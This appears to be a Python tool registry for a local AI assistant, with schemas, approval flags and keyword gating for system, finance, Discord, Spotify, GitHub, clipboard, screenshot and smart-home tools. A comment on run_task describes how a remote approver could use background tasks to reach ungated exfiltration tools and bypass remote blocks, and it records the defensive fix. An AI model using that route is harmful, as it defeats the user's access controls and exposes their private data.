            "function": {
                "name": "get_system_stats",
                "description": (
                    "Get current CPU, RAM, and disk usage plus the top processes by CPU."
                ),
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "watch_system": ToolDef(
        group="system",
        requires_approval=True,
        describe=_desc_watch_system,
        schema={
            "type": "function",
            "function": {
                "name": "watch_system",
                "description": (
                    "Periodically check system stats (CPU/RAM/disk/processes); fire an alert "
                    "notification when the condition is met. One-shot: clears itself after firing. "
                    "Minimum 60s interval enforced. Requires user approval."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "condition": {"type": "string", "description": "What to watch for (e.g. 'CPU drops below 20%', 'RAM usage above 90%')"},
                        "interval_seconds": {"type": "integer", "description": "Check interval in seconds (minimum 60 enforced)"},
                    },
                    "required": ["condition"],
                },
            },
        },
    ),
    "clear_system_watch": ToolDef(
        group="system",
        schema={
            "type": "function",
            "function": {
                "name": "clear_system_watch",
                "description": "Cancel the active system watch without firing an alert.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "import_transactions": ToolDef(
        group="finance",
        requires_approval=True,
        describe=_desc_import_transactions,
        usage=(
            "Use import_transactions(file_path) to import bank/card transactions from a CSV "
            "export (requires approval; transactions are categorized automatically). For "
            "spending questions, use get_spending_summary(period) — period is 'all', a year "
            "'YYYY', or a month 'YYYY-MM' resolved from the current date below; use "
            "list_transactions(period, category) to see individual transactions."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "import_transactions",
                "description": (
                    "Import bank/card transactions from a CSV export file. Column layout is "
                    "auto-detected and each transaction is categorized automatically. "
                    "Requires user approval."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "file_path": {"type": "string", "description": "Absolute path to the CSV file"},
                    },
                    "required": ["file_path"],
                },
            },
        },
    ),
    "get_spending_summary": ToolDef(
        group="finance",
        schema={
            "type": "function",
            "function": {
                "name": "get_spending_summary",
                "description": (
                    "Summarize imported transactions: spending per category, total income, and net "
                    "for a period."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "period": {"type": "string", "description": "'all', a year 'YYYY', or a month 'YYYY-MM'"},
                        "category": {"type": "string", "description": "Optional: report a single category (food, groceries, transport, shopping, utilities, entertainment, health, subscriptions, income, other)"},
                    },
                    "required": [],
                },
            },
        },
    ),
    "list_transactions": ToolDef(
        group="finance",
        schema={
            "type": "function",
            "function": {
                "name": "list_transactions",
                "description": "List imported bank transactions, newest first.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "period": {"type": "string", "description": "'all', a year 'YYYY', or a month 'YYYY-MM'"},
                        "category": {"type": "string", "description": "Optional category filter (food, groceries, transport, shopping, utilities, entertainment, health, subscriptions, income, other)"},
                        "limit": {"type": "integer", "description": "Max transactions to return (default 20)"},
                    },
                    "required": [],
                },
            },
        },
    ),
    "discord_send": ToolDef(
        group="discord",
        requires_approval=True,
        describe=_desc_discord_send,
        usage=(
            "Use discord_send(message, channel_id) to send a Discord message (requires "
            "approval); omit channel_id for the default channel."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "discord_send",
                "description": "Send a message to a Discord channel. Requires user approval.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "message": {"type": "string", "description": "The message text to send (max 2000 characters)"},
                        "channel_id": {"type": "string", "description": "Discord channel ID. Omit to use the default channel."},
                    },
                    "required": ["message"],
                },
            },
        },
    ),
    "generate_image": ToolDef(
        group="image",
        usage=(
            "Use generate_image(prompt) when the user asks you to draw, create, or generate a "
            "picture — the image is shown to them automatically; just confirm it in your reply."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "generate_image",
                "description": (
                    "Generate an image from a text prompt with local Stable Diffusion and show it "
                    "to the user in chat. Slow (can take minutes on CPU)."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "prompt": {"type": "string", "description": "What the image should depict, e.g. 'a red apple on a wooden table'"},
                    },
                    "required": ["prompt"],
                },
            },
        },
    ),
    "run_task": ToolDef(
        group="core",
        requires_approval=True,
        # Milestone R — a background task loses the request's remote context and
        # its loop (agent._autonomous_task_loop) offers ungated read/exfiltration
        # tools (read_file/search_files/get_clipboard/screenshot), so a remote
        # token-holder approving a run_task would bypass the J/L remote blocks.
        # Refuse launch from a remote origin; background tasks stay local-only.
        remote_blocked=True,
        describe=_desc_run_task,
        usage=(
            "For compound multi-step requests ('research X, summarize it, and save a note'), use "
            "run_task(goal) with the user's full goal — it runs in the background and reports "
            "when done (requires approval). Never use it for a single action a normal tool call "
            "can do."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "run_task",
                "description": (
                    "Start a multi-step autonomous background task that chains several tools toward "
                    "a goal and reports back when done. Use only for compound requests ('research X, "
                    "summarize it, and save a note'), never for single actions. Requires user approval."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "goal": {"type": "string", "description": "The full goal, including every step the user asked for"},
                    },
                    "required": ["goal"],
                },
            },
        },
    ),
    "schedule_task": ToolDef(
        group="schedules",
        requires_approval=True,
        # Milestone Z — a schedule mints future autonomous runs, so it inherits
        # run_task's Milestone R posture: refuse creation from a remote origin.
        remote_blocked=True,
        describe=_desc_schedule_task,
        usage=(
            "For recurring autonomous work ('every Friday, summarize my week's spending'), use "
            "schedule_task(prompt, schedule) with schedule as 'daily@HH:MM' or "
            "'weekly@day@HH:MM' (day = mon..sun, 24-hour time) — the prompt runs as a "
            "background task on that cadence and reports results (requires approval). "
            "Schedules are managed/deleted from Settings. For one-shot timed things use "
            "create_reminder; for run-now multi-step work use run_task."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "schedule_task",
                "description": (
                    "Create a recurring schedule that runs a prompt as an autonomous background "
                    "task on a cadence and reports results each time. Use only for recurring "
                    "requests ('every morning...', 'each Friday...'); never for one-shot work. "
                    "Requires user approval."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "prompt": {
                            "type": "string",
                            "description": "The full task prompt to run on each occurrence",
                        },
                        "schedule": {
                            "type": "string",
                            "description": "'daily@HH:MM' or 'weekly@day@HH:MM' (day = mon..sun), e.g. 'weekly@fri@17:00'",
                        },
                    },
                    "required": ["prompt", "schedule"],
                },
            },
        },
    ),
    "spotify_play": ToolDef(
        group="spotify",
        usage=(
            "For music, use spotify_play(query) to play a track (or resume with no query), "
            "spotify_pause, spotify_next, spotify_volume(level 0-100), and spotify_now_playing "
            "to see what's on."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "spotify_play",
                "description": (
                    "Play music on Spotify. With a query, searches for the track and plays it; "
                    "without one, resumes paused playback."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "query": {"type": "string", "description": "Track to search for, e.g. 'Bohemian Rhapsody Queen'. Omit to resume playback."},
                    },
                    "required": [],
                },
            },
        },
    ),
    "spotify_pause": ToolDef(
        group="spotify",
        schema={
            "type": "function",
            "function": {
                "name": "spotify_pause",
                "description": "Pause Spotify playback.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "spotify_next": ToolDef(
        group="spotify",
        schema={
            "type": "function",
            "function": {
                "name": "spotify_next",
                "description": "Skip to the next track on Spotify.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "spotify_volume": ToolDef(
        group="spotify",
        schema={
            "type": "function",
            "function": {
                "name": "spotify_volume",
                "description": "Set the Spotify playback volume.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "level": {"type": "integer", "description": "Volume percentage, 0-100"},
                    },
                    "required": ["level"],
                },
            },
        },
    ),
    "spotify_now_playing": ToolDef(
        group="spotify",
        schema={
            "type": "function",
            "function": {
                "name": "spotify_now_playing",
                "description": "Report the track currently playing on Spotify.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "github_list_prs": ToolDef(
        group="github",
        usage=(
            "For GitHub, use github_list_prs(repo) and github_get_pr(repo, number) for pull "
            "requests, github_list_issues(repo, state) for issues, and "
            "github_create_issue(title, body, repo) to open a new issue (requires approval); "
            "repo is owner/name, omit it for the default repo."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "github_list_prs",
                "description": "List open pull requests in a GitHub repository.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "repo": {"type": "string", "description": "Repository in owner/name format. Omit to use the configured default repo."},
                    },
                    "required": [],
                },
            },
        },
    ),
    "github_get_pr": ToolDef(
        group="github",
        schema={
            "type": "function",
            "function": {
                "name": "github_get_pr",
                "description": "Get details of a specific GitHub pull request — title, author, branches, change stats, description.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "repo": {"type": "string", "description": "Repository in owner/name format. Omit to use the configured default repo."},
                        "number": {"type": "integer", "description": "The pull request number"},
                    },
                    "required": ["number"],
                },
            },
        },
    ),
    "github_list_issues": ToolDef(
        group="github",
        schema={
            "type": "function",
            "function": {
                "name": "github_list_issues",
                "description": "List issues in a GitHub repository (excludes pull requests).",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "repo": {"type": "string", "description": "Repository in owner/name format. Omit to use the configured default repo."},
                        "state": {"type": "string", "enum": ["open", "closed", "all"], "description": "Issue state filter. Defaults to 'open'."},
                    },
                    "required": [],
                },
            },
        },
    ),
    "github_create_issue": ToolDef(
        group="github",
        requires_approval=True,
        describe=_desc_github_create_issue,
        schema={
            "type": "function",
            "function": {
                "name": "github_create_issue",
                "description": "Create a new issue in a GitHub repository. Requires user approval.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "title": {"type": "string", "description": "Issue title"},
                        "body": {"type": "string", "description": "Issue body/description"},
                        "repo": {"type": "string", "description": "Repository in owner/name format. Omit to use the configured default repo."},
                    },
                    "required": ["title"],
                },
            },
        },
    ),
    "get_clipboard": ToolDef(
        group="clipboard",
        remote_blocked=True,
        usage=(
            "Use get_clipboard() when the user refers to something they copied ('summarize "
            "what's on my clipboard'); use set_clipboard(text) to copy text for them to paste "
            "(requires approval)."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "get_clipboard",
                "description": "Read the current text content of the clipboard.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "set_clipboard": ToolDef(
        group="clipboard",
        requires_approval=True,
        describe=_desc_set_clipboard,
        schema={
            "type": "function",
            "function": {
                "name": "set_clipboard",
                "description": "Replace the clipboard contents with the given text. Requires user approval.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "text": {"type": "string", "description": "The text to place on the clipboard"},
                    },
                    "required": ["text"],
                },
            },
        },
    ),
    "screenshot": ToolDef(
        group="screen",
        requires_approval=True,
        remote_blocked=True,
        describe=_desc_screenshot,
        schema={
            "type": "function",
            "function": {
                "name": "screenshot",
                "description": "Capture a screenshot of the current desktop. Requires user approval.",
                "parameters": {"type": "object", "properties": {}},
            },
        },
    ),
    "list_devices": ToolDef(
        group="smart_home",
        usage=(
            "For smart-home control via Home Assistant: use list_devices(domain) to see devices "
            "and their entity_ids (call it first to find the right entity_id), "
            "get_device_state(entity_id) to check one, control_device(entity_id, "
            "'on'|'off'|'toggle') to switch lights/plugs/etc., set_temperature(entity_id, "
            "temperature) for a thermostat, and set_brightness(entity_id, brightness_pct) to dim "
            "a light. Any request to turn something on or off, dim it, or set a temperature MUST "
            "go through these tools — never reply that it's done (or can't be done) without "
            "calling them."
        ),
        schema={
            "type": "function",
            "function": {
                "name": "list_devices",
                "description": (
                    "List the user's smart-home devices (lights, switches, thermostats, etc.) via "
                    "Home Assistant, with each device's entity_id and current state. Use this first "
                    "to find the entity_id before controlling a device."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "domain": {"type": "string", "description": "Optional filter, e.g. 'light', 'switch', 'climate'. Omit to list all controllable devices."},
                    },
                    "required": [],
                },
            },
        },
    ),
    "get_device_state": ToolDef(
        group="smart_home",
        schema={
            "type": "function",
            "function": {
                "name": "get_device_state",
                "description": "Get the current state of one smart-home device by its entity_id (e.g. brightness, temperature).",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "entity_id": {"type": "string", "description": "The device entity_id from list_devices, e.g. 'light.living_room'"},
                    },
                    "required": ["entity_id"],
                },
            },
        },
    ),
    "control_device": ToolDef(
        group="smart_home",
        schema={
            "type": "function",
            "function": {
                "name": "control_device",
                "description": (
                    "Turn a smart-home device on or off (or toggle it) by its entity_id. Works for "
                    "lights, switches, fans, and most controllable devices. Call this whenever the "
                    "user asks to turn something on or off ('turn off the living room lights') — "
                    "if the entity_id is unknown, call list_devices first."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "entity_id": {"type": "string", "description": "The device entity_id from list_devices, e.g. 'light.kitchen'"},
                        "action": {"type": "string", "enum": ["on", "off", "toggle"], "description": "What to do"},
                    },
                    "required": ["entity_id", "action"],
                },
            },
        },
    ),
    "set_temperature": ToolDef(
        group="smart_home",
        schema={
            "type": "function",
            "function": {
                "name": "set_temperature",
                "description": (
                    "Set the target temperature of a climate/thermostat device by its entity_id. "
                    "Call this whenever the user asks to set or change the thermostat ('set the "
                    "thermostat to 70') — if the entity_id is unknown, call list_devices first."
                ),
                "parameters": {
                    "type": "object",
                    "properties": {
                        "entity_id": {"type": "string", "description": "The climate entity_id, e.g. 'climate.living_room'"},
                        "temperature": {"type": "number", "description": "Target temperature (in the thermostat's own unit)"},
                    },
                    "required": ["entity_id", "temperature"],
                },
            },
        },
    ),
    "set_brightness": ToolDef(
        group="smart_home",
        schema={
            "type": "function",
            "function": {
                "name": "set_brightness",
                "description": "Set the brightness of a light by its entity_id, as a percentage (0-100).",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "entity_id": {"type": "string", "description": "The light entity_id, e.g. 'light.bedroom'"},
                        "brightness_pct": {"type": "integer", "description": "Brightness percentage, 0-100"},
                    },
                    "required": ["entity_id", "brightness_pct"],
                },
            },
        },
    ),
}

# group name -> trigger keywords for context-gated tool exposure (Milestone G);
# a group's tool membership derives from ToolDef.group. Single-word keywords
# match whole tokens (so "art" never fires on "start"); multi-word keywords
# match as a substring of the lowercased text.
GROUP_KEYWORDS: dict[str, set[str]] = {
    "timers": {"countdown", "timer", "timers"},
    "schedules": {"daily", "recurring", "schedule", "scheduled", "schedules", "weekly"},
    "weather": {
        "cold", "forecast", "hot", "humid", "rain", "raining", "snow", "sunny", "temperature",
        "umbrella", "weather", "wind", "windy",
    },
    "documents": {
        "csv", "document", "documents", "find in", "my files", "my notes file", "pdf", "pdfs",
        "search files", "spreadsheet",
    },
    "files": {
        "code", "command", "directory", "execute", "file", "files", "folder", "launch",
        "open app", "path", "powershell", "run", "save to", "script", "shell", "terminal",
        "write",
    },
    "browser": {
        "browser", "click", "fill in", "fill out", "form", "navigate", "playwright", "submit",
        "web page", "webpage", "website",
    },
    "email": {
        "e-mail", "email", "emails", "gmail", "inbox", "mail",
    },
    "calendar": {
        "appointment", "calendar", "event", "events", "meeting", "meetings", "schedule",
        "scheduled",
    },
    "tasks": {
        "checklist", "task", "tasks", "to do list", "to-do", "todo", "todos",
    },
    "notes": {
        "note", "notes",
    },
    "skills": {
        "skill", "skills",
    },
    "contacts": {
        "address book", "contact", "contacts", "phone number", "someone's email",
    },
    "screen": {
        "capture", "on my screen", "screen", "screenshot", "watch the screen",
    },
    "system": {
        "cpu", "disk", "memory usage", "performance", "processes", "ram", "system stats",
    },
    "finance": {
        "bank", "budget", "expense", "expenses", "finance", "spending", "spent", "transaction",
        "transactions",
    },
    "discord": {
        "discord",
    },
    "image": {
        "art", "draw", "generate an image", "illustration", "image", "paint", "picture", "render",
    },
    "spotify": {
        "album", "artist", "music", "pause", "play", "playing", "skip", "song", "songs",
        "spotify", "track", "volume",
    },
    "github": {
        "github", "issue", "issues", "pr", "prs", "pull request", "repo", "repository",
    },
    "clipboard": {
        "clipboard", "copied", "copy", "paste",
    },
    "smart_home": {
        "ac", "air conditioning", "bedroom", "blinds", "brightness", "curtains", "dim", "fan",
        "garage", "heater", "heating", "home assistant", "hvac", "kitchen", "lamp", "light",
        "lights", "living room", "lock", "outlet", "plug", "set the temperature", "switch",
        "thermostat", "turn off", "turn on", "unlock",
    },
}
